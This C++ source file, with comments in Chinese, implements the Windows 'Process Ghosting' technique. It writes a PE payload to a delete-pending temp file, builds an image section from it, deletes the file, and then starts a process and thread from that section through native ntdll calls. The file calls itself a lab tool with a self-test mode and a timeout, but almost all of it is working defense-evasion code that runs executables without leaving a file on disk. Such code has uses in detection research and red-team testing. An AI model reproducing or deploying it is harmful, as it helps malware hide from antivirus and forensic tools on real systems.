bool fileToBytes(const std::wstring& path, size_t cap, std::vector<uint8_t>& out, int& rc, std::string& err) {
    std::ifstream f(path, std::ios::binary | std::ios::ate);
    if (!f) { rc = 1; err = "E_NOT_FOUND: cannot open payload"; return false; }
    std::streamoff sz = f.tellg();
    if (sz <= 0 || (uint64_t)sz > cap) { rc = (sz <= 0) ? 1 : 3; err = (sz <= 0) ? "E_NOT_FOUND: empty payload" : "E_VERIFY: payload over 64 MiB"; return false; }
    f.seekg(0, std::ios::beg);
    out.assign((size_t)sz, 0);
    if (!f.read((char*)out.data(), sz)) { rc = 1; err = "E_NOT_FOUND: short read"; return false; }
    return true;
}

// ---- PE 头校验：PE32+/AMD64 可执行文件、无外部导入/TLS/CLR ----
struct PeInfo { DWORD entryRva, sizeOfImage, sizeOfHeaders, numSections; uint64_t preferredBase; };
static inline uint16_t rd16(const uint8_t* p) { return (uint16_t)(p[0] | (p[1] << 8)); }
static inline uint32_t rd32(const uint8_t* p) { return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24); }
static inline uint64_t rd64(const uint8_t* p) { return (uint64_t)rd32(p) | ((uint64_t)rd32(p + 4) << 32); }
static inline uint32_t alignUp(uint32_t v, uint32_t a) { return (v + a - 1) & ~(a - 1); }
bool validatePe(const std::vector<uint8_t>& b, PeInfo& info, std::string& err) {
    const uint8_t* p = b.data(); size_t n = b.size();
    if (n < 0x40 || p[0] != 'M' || p[1] != 'Z') { err = "E_VERIFY: missing MZ"; return false; }
    uint32_t lfa = rd32(p + 0x3C); // e_lfanew
    if (lfa > n - 0x18 || lfa < 0x40 || std::memcmp(p + lfa, "PE\0\0", 4) != 0) { err = "E_VERIFY: bad PE signature"; return false; }
    const uint8_t* coff = p + lfa + 4;
    info.numSections = rd16(coff + 2);
    uint16_t optSize = rd16(coff + 16), chars = rd16(coff + 18);
    if (rd16(coff) != IMAGE_FILE_MACHINE_AMD64 || !(chars & IMAGE_FILE_EXECUTABLE_IMAGE) || (chars & IMAGE_FILE_DLL)) {
        err = "E_VERIFY: require AMD64 EXE"; return false;
    }
    if (optSize < 0x70 || (size_t)lfa + 24 + optSize > n) { err = "E_VERIFY: optional header truncated"; return false; }
    const uint8_t* opt = coff + 20;
    if (rd16(opt) != IMAGE_NT_OPTIONAL_HDR64_MAGIC) { err = "E_VERIFY: require PE32+"; return false; }
    info.entryRva = rd32(opt + 0x10);
    info.preferredBase = rd64(opt + 0x18);
    uint32_t secAlign = rd32(opt + 0x20), fileAlign = rd32(opt + 0x24);
    info.sizeOfImage = rd32(opt + 0x38); info.sizeOfHeaders = rd32(opt + 0x3C);
    uint32_t nrva = rd32(opt + 0x6C);
    if (secAlign < 0x1000 || (secAlign & (secAlign - 1)) || fileAlign < 0x200 ||
        info.sizeOfImage < 0x1000 || info.sizeOfImage > (64u << 20) || (info.sizeOfImage % secAlign) ||
        info.sizeOfHeaders < 0x40 || info.sizeOfHeaders > n || info.entryRva == 0 || info.entryRva >= info.sizeOfImage ||
        info.preferredBase < 0x10000 || info.preferredBase > 0x00007FFFFFFF0000ULL) {
        err = "E_VERIFY: invalid optional header fields"; return false;
    }
    // 目录索引：1=IMPORT、9=TLS、13=DELAY_IMPORT、14=COM_DESCRIPTOR；NtCreateProcessEx 不运行加载器
    const uint8_t* dd = opt + 0x70;
    for (uint32_t idx : {1u, 9u, 13u, 14u}) {
        if (idx < nrva && (size_t)(dd + idx * 8 + 8) <= opt + optSize &&
            (rd32(dd + idx * 8) || rd32(dd + idx * 8 + 4))) {
            err = "E_VERIFY: import/TLS/CLR directory must be empty"; return false;
        }
    }
    if (info.numSections == 0 || info.numSections > 96 ||
        (size_t)lfa + 24 + optSize + info.numSections * 40 > n) { err = "E_VERIFY: section table out of bounds"; return false; }
    const uint8_t* sec = opt + optSize;
    for (uint16_t i = 0; i < info.numSections; ++i) {
        const uint8_t* sh = sec + i * 40;
        uint32_t vsize = rd32(sh + 8), va = rd32(sh + 12), rawSize = rd32(sh + 16), rawPtr = rd32(sh + 20);
        if (vsize > (64u << 20) || va % secAlign || rawSize > 0 && (uint64_t)rawPtr + rawSize > n ||
            (uint64_t)va + alignUp(std::max(vsize, rawSize), secAlign) > info.sizeOfImage) {
            err = "E_VERIFY: section range invalid"; return false;
        }
    }
    return true;
}

// ---- 环境块与进程参数：过滤 CSKF_*，按原地址复制归一化参数 ----
std::vector<wchar_t> buildCleanEnvironment() {
    const wchar_t* src = GetEnvironmentStringsW();
    std::vector<wchar_t> out;
    if (!src) return out;
    for (const wchar_t* e = src; *e; ) {
        bool sensitive = _wcsnicmp(e, L"CSKF_", 5) == 0; // 不把 D02 注入值带入子进程
        if (!sensitive) {
            size_t len = wcslen(e) + 1;
            out.insert(out.end(), e, e + len);
        }
        e += wcslen(e) + 1;
    }
    out.push_back(L'\0'); // 双 NUL 结束
    FreeEnvironmentStringsW((LPWCH)src);
    return out;
}
size_t measureEnvBlock(const wchar_t* p, size_t capBytes) {
    if (!p) return 0;
    size_t bytes = 0;
    while (bytes + sizeof(wchar_t) * 2 <= capBytes) {
        if (!p[bytes / sizeof(wchar_t)] && !p[bytes / sizeof(wchar_t) + 1]) return bytes + sizeof(wchar_t) * 2;
        bytes += sizeof(wchar_t);
    }
    return 0;
}
void makeUs(UNICODE_STRING& us, const std::wstring& s) {
    us.Length = (USHORT)(s.size() * sizeof(wchar_t));
    us.MaximumLength = (USHORT)(us.Length + sizeof(wchar_t));
    us.Buffer = const_cast<PWSTR>(s.c_str());
}

// ---- ntdll 函数指针表 ----
struct NtApi {
    NTSTATUS (NTAPI *CreateFile)(PHANDLE, ACCESS_MASK, MY_OBJECT_ATTRIBUTES*, MY_IO_STATUS_BLOCK*,
        MY_LARGE_INTEGER*, ULONG, ULONG, ULONG, ULONG, PVOID, ULONG);
    NTSTATUS (NTAPI *WriteFile)(HANDLE, HANDLE, PVOID, PVOID, MY_IO_STATUS_BLOCK*, PVOID, ULONG, MY_LARGE_INTEGER*, PULONG);
    NTSTATUS (NTAPI *SetInformationFile)(HANDLE, MY_IO_STATUS_BLOCK*, PVOID, ULONG, int);
    NTSTATUS (NTAPI *CreateSection)(PHANDLE, ACCESS_MASK, MY_OBJECT_ATTRIBUTES*, MY_LARGE_INTEGER*, ULONG, ULONG, HANDLE);
    NTSTATUS (NTAPI *Close)(HANDLE);
    NTSTATUS (NTAPI *CreateProcessEx)(PHANDLE, ACCESS_MASK, MY_OBJECT_ATTRIBUTES*, HANDLE, ULONG, HANDLE, HANDLE, HANDLE, BOOLEAN);
    NTSTATUS (NTAPI *QueryInformationProcess)(HANDLE, int, PVOID, ULONG, PULONG);
    NTSTATUS (NTAPI *ReadVirtualMemory)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
    NTSTATUS (NTAPI *WriteVirtualMemory)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
    NTSTATUS (NTAPI *CreateThreadEx)(PHANDLE, ACCESS_MASK, MY_OBJECT_ATTRIBUTES*, HANDLE, PVOID, PVOID, ULONG, ULONG_PTR, SIZE_T, SIZE_T, PVOID);
    NTSTATUS (NTAPI *CreateProcessParametersEx)(MY_RTL_USER_PROCESS_PARAMETERS**, PUNICODE_STRING, PUNICODE_STRING,
        PUNICODE_STRING, PUNICODE_STRING, PVOID, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, ULONG);
    NTSTATUS (NTAPI *DestroyProcessParameters)(PVOID);
};
template <typename T> bool bind(T& fn, HMODULE m, const char* name) {
    fn = reinterpret_cast<T>(GetProcAddress(m, name));
    return fn != nullptr;
}
bool resolveNt(NtApi& a) {
    HMODULE m = GetModuleHandleW(L"ntdll.dll");
    if (!m) return false;
    return bind(a.CreateFile, m, "NtCreateFile") && bind(a.WriteFile, m, "NtWriteFile") &&
           bind(a.SetInformationFile, m, "NtSetInformationFile") && bind(a.CreateSection, m, "NtCreateSection") &&
           bind(a.Close, m, "NtClose") && bind(a.CreateProcessEx, m, "NtCreateProcessEx") &&
           bind(a.QueryInformationProcess, m, "NtQueryInformationProcess") &&
           bind(a.ReadVirtualMemory, m, "NtReadVirtualMemory") && bind(a.WriteVirtualMemory, m, "NtWriteVirtualMemory") &&
           bind(a.CreateThreadEx, m, "NtCreateThreadEx") &&
           bind(a.CreateProcessParametersEx, m, "RtlCreateProcessParametersEx") &&
           bind(a.DestroyProcessParameters, m, "RtlDestroyProcessParameters");
}
void classifyNt(NTSTATUS st, int& rc, const char*& err) {
    if (st == STATUS_ACCESS_DENIED || st == STATUS_SHARING_VIOLATION) { rc = 4; err = "E_PERM: access denied"; }
    else if (st == STATUS_DELETE_PENDING) { rc = 3; err = "E_VERIFY: STATUS_DELETE_PENDING"; }
    else if (st == STATUS_CANNOT_DELETE) { rc = 3; err = "E_VERIFY: STATUS_CANNOT_DELETE"; }
    else if (st == STATUS_FILE_DELETED) { rc = 3; err = "E_VERIFY: STATUS_FILE_DELETED"; }
    else if (st == STATUS_IMAGE_MACHINE_TYPE_MISMATCH) { rc = 3; err = "E_VERIFY: image machine mismatch"; }
    else if (st == STATUS_INVALID_IMAGE_FORMAT) { rc = 3; err = "E_VERIFY: invalid image format"; }
    else if (st == STATUS_INVALID_PARAMETER || st == STATUS_INFO_LENGTH_MISMATCH) { rc = 3; err = "E_VERIFY: invalid parameter"; }
    else { rc = 2; err = "E_INTERNAL: native call failed"; }
}
struct HandleGuard {
    HANDLE h = nullptr;
    NTSTATUS (NTAPI *closeFn)(HANDLE) = nullptr;
    ~HandleGuard() { if (h && h != INVALID_HANDLE_VALUE && closeFn) closeFn(h); }
    void set(HANDLE nh, NTSTATUS (NTAPI *fn)(HANDLE)) { h = nh; closeFn = fn; }
    HANDLE release() { HANDLE t = h; h = nullptr; return t; }
};

// 构造并写入子进程参数块：归一化块与环境块必须留在原地地址
bool setupParams(const NtApi& api, HANDLE hProcess, PVOID remotePeb,
                 const std::wstring& payloadFull, std::string& err) {
    MY_PROCESS_BASIC_INFORMATION lpbi = {}; ULONG ret = 0;
    NTSTATUS st = api.QueryInformationProcess(GetCurrentProcess(), 0, &lpbi, sizeof(lpbi), &ret);
    if (!NT_SUCCESS(st) || !lpbi.PebBaseAddress) { err = "E_INTERNAL: local PEB query failed"; return false; }
    MY_PEB myPeb = {}; SIZE_T rd = 0;
    st = api.ReadVirtualMemory(GetCurrentProcess(), lpbi.PebBaseAddress, &myPeb, sizeof(myPeb), &rd);
    if (!NT_SUCCESS(st) || rd != sizeof(myPeb)) { err = "E_INTERNAL: local PEB read failed"; return false; }
    std::wstring dir, sysDir, cmd = L"\"" + payloadFull + L"\"";
    wchar_t dbuf[MAX_PATH], sbuf[MAX_PATH];
    DWORD dn = GetCurrentDirectoryW(MAX_PATH, dbuf); dir.assign(dbuf, dn);
    DWORD sn = GetSystemDirectoryW(sbuf, MAX_PATH); sysDir.assign(sbuf, sn);
    UNICODE_STRING uImg, uDll, uCur, uCmd, uTitle, uDesk = {}, uEmpty = {};
    makeUs(uImg, payloadFull); makeUs(uDll, sysDir); makeUs(uCur, dir); makeUs(uCmd, cmd);
    uTitle.Length = uTitle.MaximumLength = uEmpty.Length = uEmpty.MaximumLength = 0;
    uTitle.Buffer = uEmpty.Buffer = nullptr;
    // 从本进程 PEB+0xC0 取 DesktopInfo（x64 RTL_USER_PROCESS_PARAMETERS 布局），可缺省
    const MY_RTL_USER_PROCESS_PARAMETERS* lp = (const MY_RTL_USER_PROCESS_PARAMETERS*)myPeb.ProcessParameters;
    PUNICODE_STRING desktopInfo = nullptr;
    if (lp && lp->Length >= 0xD0) {
        const UNICODE_STRING* d = (const UNICODE_STRING*)((const BYTE*)lp + 0xC0);
        if (d->Length && d->Buffer) { uDesk = *d; desktopInfo = &uDesk; }
    }
    std::vector<wchar_t> env = buildCleanEnvironment(); // 已过滤 CSKF_*
    MY_RTL_USER_PROCESS_PARAMETERS* params = nullptr;
    st = api.CreateProcessParametersEx(&params, &uImg, &uDll, &uCur, &uCmd,
        env.data(), &uTitle, desktopInfo, nullptr, nullptr, RTL_USER_PROC_PARAMS_NORMALIZED);
    if (!NT_SUCCESS(st) || !params || params->Length == 0 || params->Length > (4u << 20)) {
        if (params) api.DestroyProcessParameters(params);
        err = "E_INTERNAL: RtlCreateProcessParametersEx failed"; return false;
    }
    struct ParamGuard { NTSTATUS (NTAPI *fn)(PVOID); PVOID p; ~ParamGuard() { if (p && fn) fn(p); } } pg{ api.DestroyProcessParameters, params };
    // 归一化参数块内字符串/环境可能是相对基址的偏移，也可能是绝对指针；两种都兼容。
    uintptr_t envAddr = 0; size_t envBytes = 0;
    if (params->Environment) {
        uintptr_t raw = (uintptr_t)params->Environment;
        envAddr = (raw < params->Length) ? (uintptr_t)params + raw : raw;
        envBytes = measureEnvBlock((const wchar_t*)envAddr, 1u << 20);
        if (envBytes == 0) { err = "E_VERIFY: environment block invalid"; return false; }
    }
    // 必须在与原地址完全相同的地址分配：换地址会使归一化偏移全部失效。
    PVOID remoteParams = VirtualAllocEx(hProcess, params, params->Length, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (remoteParams != (PVOID)params) { err = "E_INTERNAL: cannot reserve params at original address"; return false; }
    SIZE_T wr = 0;
    st = api.WriteVirtualMemory(hProcess, params, params, params->Length, &wr);
    if (!NT_SUCCESS(st) || wr != params->Length) { err = "E_INTERNAL: params write short"; return false; }
    bool envInside = envAddr && envBytes && envAddr >= (uintptr_t)params && envAddr + envBytes <= (uintptr_t)params + params->Length;
    if (envAddr && !envInside) {
        PVOID remoteEnv = VirtualAllocEx(hProcess, (LPVOID)envAddr, envBytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (remoteEnv != (LPVOID)envAddr) { err = "E_INTERNAL: cannot reserve env at original address"; return false; }
        st = api.WriteVirtualMemory(hProcess, (PVOID)envAddr, (PVOID)envAddr, envBytes, &wr);
        if (!NT_SUCCESS(st) || wr != envBytes) { err = "E_INTERNAL: env write short"; return false; }
    }
    // 写入目标必须是子进程 PEB 的远程地址 + ProcessParameters 偏移（不是本地副本字段）。
    PVOID paramPtr = (PVOID)params;
    st = api.WriteVirtualMemory(hProcess, (BYTE*)remotePeb + offsetof(MY_PEB, ProcessParameters),
        &paramPtr, sizeof(paramPtr), &wr);
    if (!NT_SUCCESS(st) || wr != sizeof(paramPtr)) { err = "E_INTERNAL: PEB.ProcessParameters write failed"; return false; }
    return true;
}

int runGhost(const Config& cfg, const std::vector<uint8_t>& payload, const PeInfo& pe, const std::wstring& payloadFull) {
    NtApi api = {};
    if (!resolveNt(api)) { LOG(ERROR, "api.resolved", 2, "ntdll export resolution failed", "E_INTERNAL"); return 2; }
    LOG(INFO, "api.resolved", 0, "ntdll exports resolved");
    // 1) 在用户临时目录创建唯一文件；NT 路径 \??\ 前缀对应 Win32 DOS 设备路径。
    wchar_t tdir[MAX_PATH]; DWORD tn = GetTempPathW(MAX_PATH, tdir);
    if (tn == 0 || tn >= MAX_PATH) { LOG(ERROR, "file.created", 1, "GetTempPathW failed", "E_ARG"); return 1; }
    std::wstring tempFull; bool created = false;
    for (int seq = 0; seq < 32; ++seq) {
        wchar_t name[128];
        std::swprintf(name, 128, L"cskf-ghost-%lu-%llu-%d.tmp", GetCurrentProcessId(),
            (unsigned long long)GetTickCount64(), seq);
        tempFull = std::wstring(tdir, tn) + name;
        if (GetFileAttributesW(tempFull.c_str()) == INVALID_FILE_ATTRIBUTES) { created = true; break; }
    }
    if (!created || tempFull.size() > 260) { LOG(ERROR, "file.created", 1, "cannot pick unique temp path", "E_ARG"); return 1; }
    std::wstring ntPath = L"\\??\\" + tempFull;
    UNICODE_STRING us = {}; makeUs(us, ntPath);
    MY_OBJECT_ATTRIBUTES oa = {}; myInitObjAttr(oa, &us);
    MY_IO_STATUS_BLOCK iosb = {};
    HANDLE hFileRaw = nullptr;
    // DELETE 权限必需；FILE_SUPERSEDE 覆盖 GetTempFileName 风格的空文件；不共享 DELETE。
    NTSTATUS st = api.CreateFile(&hFileRaw, SYNCHRONIZE | GENERIC_READ | GENERIC_WRITE | DELETE,
        &oa, &iosb, nullptr, FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ | FILE_SHARE_WRITE,
        FILE_SUPERSEDE, FILE_SYNCHRONOUS_IO_NONALERT | FILE_NON_DIRECTORY_FILE, nullptr, 0);
    if (!NT_SUCCESS(st)) {
        int rc; const char* e; classifyNt(st, rc, e);
        LOG(ERROR, "file.created", rc, "NtCreateFile failed", e); return rc;
    }
    HandleGuard hFile; hFile.set(hFileRaw, api.Close);
    LOG(INFO, "file.created", 0, "temp file opened with DELETE access");
    // 2) 通过仍打开的文件句柄写入完整 PE；ByteOffset 显式推进，核对短写。
    size_t off = 0;
    while (off < payload.size()) {
        ULONG chunk = (ULONG)std::min<size_t>(payload.size() - off, 1u << 20);
        MY_LARGE_INTEGER li = {}; li.QuadPart = (LONGLONG)off;
        iosb = {};
        st = api.WriteFile(hFile.h, nullptr, nullptr, nullptr, &iosb,
            (PVOID)(payload.data() + off), chunk, &li, nullptr);
        if (!NT_SUCCESS(st) || iosb.Information != chunk) {
            int rc; const char* e = "E_VERIFY: short write";
            if (!NT_SUCCESS(st)) classifyNt(st, rc, e); else rc = 3;
            LOG(ERROR, "file.written", rc, "NtWriteFile failed", e);
            DeleteFileW(tempFull.c_str()); return rc;
        }
        off += chunk;
    }
    LOG(INFO, "file.written", 0, "payload written to temp file", nullptr, (long long)payload.size());
    // 3) 置删除挂起。此刻 SEC_IMAGE 尚未建立，NtClose 后文件才会被取消链接。
    if (cfg.dispositionEx == 0) {
        MY_FILE_DISPOSITION_INFORMATION di = { TRUE };
        st = api.SetInformationFile(hFile.h, &iosb, &di, sizeof(di), FileDispositionInformation);
    } else {
        MY_FILE_DISPOSITION_INFORMATION_EX di = { FILE_DISPOSITION_DELETE };
        st = api.SetInformationFile(hFile.h, &iosb, &di, sizeof(di), FileDispositionInformationEx);
    }
    if (!NT_SUCCESS(st)) {
        int rc; const char* e; classifyNt(st, rc, e);
        LOG(ERROR, "file.disposition", rc, "set delete-pending failed", e);
        DeleteFileW(tempFull.c_str()); return rc;
    }
    LOG(INFO, "file.disposition", 0, cfg.dispositionEx ? "delete pending set via FileDispositionInformationEx"
                                                        : "delete pending set via FileDispositionInformation");
    // 4) 从删除挂起文件建 SEC_IMAGE 节，然后关闭唯一文件句柄完成删除。
    HANDLE hSectionRaw = nullptr;
    st = api.CreateSection(&hSectionRaw, SECTION_ALL_ACCESS, nullptr, nullptr, PAGE_READONLY, SEC_IMAGE, hFile.h);
    if (!NT_SUCCESS(st)) {
        int rc; const char* e; classifyNt(st, rc, e);
        MY_FILE_DISPOSITION_INFORMATION cancel = { FALSE }; // 失败则撤销删除挂起
        api.SetInformationFile(hFile.h, &iosb, &cancel, sizeof(cancel), FileDispositionInformation);
        DeleteFileW(tempFull.c_str());
        LOG(ERROR, "section.created", rc, "NtCreateSection(SEC_IMAGE) failed", e); return rc;
    }
    HandleGuard hSection; hSection.set(hSectionRaw, api.Close);
    LOG(INFO, "section.created", 0, "SEC_IMAGE section created from delete-pending file");
    api.Close(hFile.release()); // 最后一个句柄关闭 → 卷上取消链接；日志不记录具体临时路径
    LOG(INFO, "file.deleted", 0, "file handle closed; deletion completed");

    // 5) 由 Section 创建进程：不走 CreateProcessW/NtCreateUserProcess，无加载器初始化。
    HANDLE hProcessRaw = nullptr;
    st = api.CreateProcessEx(&hProcessRaw, PROCESS_ALL_ACCESS, nullptr, NtCurrentProcess(),
        PS_INHERIT_HANDLES, hSection.h, nullptr, nullptr, FALSE);
    if (!NT_SUCCESS(st)) {
        int rc; const char* e; classifyNt(st, rc, e);
        LOG(ERROR, "process.created", rc, "NtCreateProcessEx failed", e); return rc;
    }
    HandleGuard hProcess; hProcess.set(hProcessRaw, api.Close);
    LOG(INFO, "process.created", 0, "process created from section", nullptr);

    // 6) 读取子进程 PEB，计算入口 = ImageBaseAddress + AddressOfEntryPoint。
    MY_PROCESS_BASIC_INFORMATION pbi = {}; ULONG ret = 0;
    st = api.QueryInformationProcess(hProcess.h, 0, &pbi, sizeof(pbi), &ret);
    MY_PEB childPeb = {}; SIZE_T rd = 0;
    if (NT_SUCCESS(st) && pbi.PebBaseAddress) {
        st = api.ReadVirtualMemory(hProcess.h, pbi.PebBaseAddress, &childPeb, sizeof(childPeb), &rd);
    }
    if (!NT_SUCCESS(st) || rd != sizeof(childPeb) || !childPeb.ImageBaseAddress) {
        int rc; const char* e; classifyNt(st, rc, e);
        TerminateProcess(hProcess.h, 1); WaitForSingleObject(hProcess.h, 5000);
        LOG(ERROR, "peb.read", rc, "child PEB ImageBaseAddress read failed", e); return rc;
    }
    PVOID entry = (PVOID)((uintptr_t)childPeb.ImageBaseAddress + pe.entryRva);
    LOG(INFO, "peb.read", 0, "child PEB read; entry computed");

    std::string perr;
    if (!setupParams(api, hProcess.h, pbi.PebBaseAddress, payloadFull, perr)) {
        TerminateProcess(hProcess.h, 1); WaitForSingleObject(hProcess.h, 5000);
        LOG(ERROR, "params.ready", 2, "process parameters setup failed", perr.c_str()); return 2;
    }
    LOG(INFO, "params.ready", 0, "normalized process parameters copied to PEB");

    // 7) 初始线程：StartRoutine 是 PE 入口地址，Argument 为空，CRT 从 PEB 取参数。
    HANDLE hThreadRaw = nullptr;
    st = api.CreateThreadEx(&hThreadRaw, THREAD_ALL_ACCESS, nullptr, hProcess.h, entry,
        nullptr, 0, 0, 0, 0, nullptr);
    if (!NT_SUCCESS(st)) {
        int rc; const char* e; classifyNt(st, rc, e);
        TerminateProcess(hProcess.h, 1); WaitForSingleObject(hProcess.h, 5000);
        LOG(ERROR, "thread.created", rc, "NtCreateThreadEx failed", e); return rc;
    }
    HandleGuard hThread; hThread.set(hThreadRaw, api.Close);
    LOG(INFO, "thread.created", 0, "initial thread created");

    // 8) 等待自备测试进程退出并读退出码；超时则终止自建子进程。
    DWORD wait = WaitForSingleObject(hProcess.h, cfg.waitMs);
    if (wait == WAIT_TIMEOUT) {
        TerminateProcess(hProcess.h, 1); WaitForSingleObject(hProcess.h, 5000);
        LOG(WARN, "terminate.ok", 2, "wait timed out; ghost process terminated", "E_TIMEOUT");
        return 2;
    }
    if (wait != WAIT_OBJECT_0) { LOG(ERROR, "process.exited", 2, "WaitForSingleObject failed", "E_INTERNAL"); return 2; }
    DWORD code = 0;
    if (!GetExitCodeProcess(hProcess.h, &code)) { LOG(ERROR, "process.exited", 2, "GetExitCodeProcess failed", "E_INTERNAL"); return 2; }
    if (code != 0) { LOG(ERROR, "process.exited", 2, "ghost process exited nonzero", "E_INTERNAL"); return 2; }
    LOG(INFO, "process.exited", 0, "ghost process exited: exit_code=0");
    return 0;
}

int wmain(int argc, wchar_t** argv) {
    Config cfg;
    std::string cliPayload, cliConfig, cliLevel;
    bool cliPayloadSet = false, cliConfigSet = false, cliLevelSet = false;

    // 命令行解析：未知参数、缺值或语法错误 → 1 (E_ARG)
    for (int i = 1; i < argc; ++i) {
        std::wstring a = argv[i];
        auto needVal = [&](std::string& dst, bool& set) -> bool {
            if (i + 1 >= argc) return false;
            dst = wideToUtf8(argv[++i]); set = true; return !dst.empty();
        };
        if (a == L"--help") {
            std::printf("ProcessGhosting (R-C2X-21) -- lab only\n"
                "  --payload <PE>  --config <json>  --log-level DEBUG|INFO|WARN|ERROR\n"
                "  --wait-ms 1000..600000  --disposition classic|ex  --selftest\n");
            return 0;
        } else if (a == L"--payload") { if (!needVal(cliPayload, cliPayloadSet)) { LOG(ERROR, "fatal", 1, "bad --payload", "E_ARG"); return 1; } }
        else if (a == L"--config") { if (!needVal(cliConfig, cliConfigSet)) { LOG(ERROR, "fatal", 1, "bad --config", "E_ARG"); return 1; } }
        else if (a == L"--log-level") { if (!needVal(cliLevel, cliLevelSet)) { LOG(ERROR, "fatal", 1, "bad --log-level", "E_ARG"); return 1; } }
        else if (a == L"--wait-ms") {
            if (i + 1 >= argc) { LOG(ERROR, "fatal", 1, "missing --wait-ms", "E_ARG"); return 1; }
            std::wstring v = argv[++i]; wchar_t* end = nullptr;
            unsigned long n = wcstoul(v.c_str(), &end, 10);
            if (*end || n < 1000 || n > 600000) { LOG(ERROR, "fatal", 1, "invalid --wait-ms", "E_ARG"); return 1; }
            cfg.waitMs = (DWORD)n;
        } else if (a == L"--disposition") {
            if (i + 1 >= argc) { LOG(ERROR, "fatal", 1, "missing --disposition", "E_ARG"); return 1; }
            std::wstring v = argv[++i];
            if (v == L"classic") cfg.dispositionEx = 0;
            else if (v == L"ex") cfg.dispositionEx = 1;
            else { LOG(ERROR, "fatal", 1, "invalid --disposition", "E_ARG"); return 1; }
        } else if (a == L"--selftest") cfg.selftest = true;
        else { LOG(ERROR, "fatal", 1, "unknown argument", "E_ARG"); return 1; }
    }

    // 配置入口路径：--config > CSKF_CONFIG > CSKF_CONFIG_DEFAULT
    std::string cfgPath = CSKF_CONFIG_DEFAULT;
    if (cliConfigSet) { cfgPath = cliConfig; cfg.configExplicit = true; }
    else if (const wchar_t* e = _wgetenv(L"CSKF_CONFIG")) { if (*e) { cfgPath = wideToUtf8(e); cfg.configExplicit = true; } }
    std::wstring cfgFull; std::string guardErr;
    if (!pathGuard(utf8ToWide(cfgPath), cfgFull, guardErr)) { LOG(ERROR, "fatal", 1, "invalid config path", "E_ARG"); return 1; }
    LOG(INFO, "config.load", 0, "resolving config");

    // JSON 层：显式路径不存在 → 1 (E_ARG)；默认路径不存在则跳过；非法 JSON → 3 (E_JSON)
    std::string jsonPayload, jsonLevel; size_t unknownCount = 0;
    bool jsonHasPayload = false, jsonHasLevel = false;
    std::ifstream cf(cfgFull, std::ios::binary);
    if (cf) {
        std::vector<uint8_t> raw((std::istreambuf_iterator<char>(cf)), std::istreambuf_iterator<char>());
        if (raw.size() > (1u << 20)) { LOG(ERROR, "fatal", 3, "config > 1 MiB", "E_JSON"); return 3; }
        std::string text((const char*)raw.data(), raw.size());
        if (text.size() >= 3 && (unsigned char)text[0] == 0xEF && (unsigned char)text[1] == 0xBB && (unsigned char)text[2] == 0xBF) {
            LOG(ERROR, "fatal", 3, "config has UTF-8 BOM", "E_JSON"); return 3;
        }
        std::wstring check = utf8ToWide(text);
        if (check.empty() && !text.empty()) { LOG(ERROR, "fatal", 3, "config is not valid UTF-8", "E_JSON"); return 3; }
        JVal root; JsonParser jp(text);
        if (!jp.parse(root) || root.type != JVal::Object) { LOG(ERROR, "fatal", 3, "invalid JSON config", "E_JSON"); return 3; }
        auto it = root.obj.find("payload_pe");
        if (it != root.obj.end()) {
            if (it->second.type != JVal::String) { LOG(ERROR, "fatal", 3, "payload_pe type mismatch", "E_VERIFY"); return 3; }
            jsonPayload = it->second.str; jsonHasPayload = true;
        }
        it = root.obj.find("log_level");
        if (it != root.obj.end()) {
            if (it->second.type != JVal::String) { LOG(ERROR, "fatal", 3, "log_level type mismatch", "E_VERIFY"); return 3; }
            jsonLevel = it->second.str; jsonHasLevel = true;
        }
        unknownCount = root.obj.size() - (size_t)jsonHasPayload - (size_t)jsonHasLevel;
    } else if (cfg.configExplicit) {
        LOG(ERROR, "fatal", 1, "explicit config not found", "E_ARG"); return 1;
    }

    // 四层合并：命令行 > 环境变量 > JSON > 编译宏
    std::string payload = CSKF_PAYLOAD_PE_DEFAULT, level = CSKF_LOG_LEVEL_DEFAULT;
    bool payloadExplicit = false;
    if (jsonHasPayload && !jsonPayload.empty()) { payload = jsonPayload; payloadExplicit = true; }
    if (const char* e = std::getenv("CSKF_PAYLOAD_PE")) { if (*e) { payload = e; payloadExplicit = true; } }
    if (cliPayloadSet) { payload = cliPayload; payloadExplicit = true; }
    if (jsonHasLevel && !jsonLevel.empty()) level = jsonLevel;
    if (const char* e = std::getenv("CSKF_LOG_LEVEL")) { if (*e) level = e; }
    if (cliLevelSet) level = cliLevel;
    g_minLevel = parseLevel(level);
    if (g_minLevel < 0) { LOG(ERROR, "fatal", 1, "invalid log level", "E_ARG"); return 1; }
    if (unknownCount) LOG(WARN, "config.unknown", 0, "unknown JSON fields ignored: " + std::to_string(unknownCount));

    if (!payloadExplicit) { LOG(ERROR, "fatal", 1, "payload must come from CLI/env/JSON", "E_ARG"); return 1; }
    std::wstring payloadFull;
    if (!pathGuard(utf8ToWide(payload), payloadFull, guardErr)) {
        LOG(ERROR, "fatal", 1, "payload path rejected by guardrail", "E_ARG"); return 1;
    }
    LOG(INFO, "config.loaded", 0, "config merged: disposition=" + std::string(cfg.dispositionEx ? "ex" : "classic") +
        " wait_ms=" + std::to_string(cfg.waitMs) + " log_level=" + level);

    std::vector<uint8_t> payloadBytes; PeInfo pe = {}; int rc = 0; std::string err;
    if (!fileToBytes(payloadFull, 64ull << 20, payloadBytes, rc, err)) { LOG(ERROR, "fatal", rc, "payload read failed", err.c_str()); return rc; }
    if (!validatePe(payloadBytes, pe, err)) { LOG(ERROR, "fatal", 3, "PE header validation failed", err.c_str()); return 3; }
    LOG(INFO, "pe.checked", 0, "PE32+ AMD64 verified: sections=" + std::to_string(pe.numSections));

    if (cfg.selftest) {
        LOG(INFO, "selftest.begin", 0, "selftest started; no file or process created");
        LOG(INFO, "selftest.log", 0, "sample stderr JSON Lines emitted");
        LOG(INFO, "selftest.ok", 0, "selftest passed");
        return 0;
    }
    return runGhost(cfg, payloadBytes, pe, payloadFull);
}
```
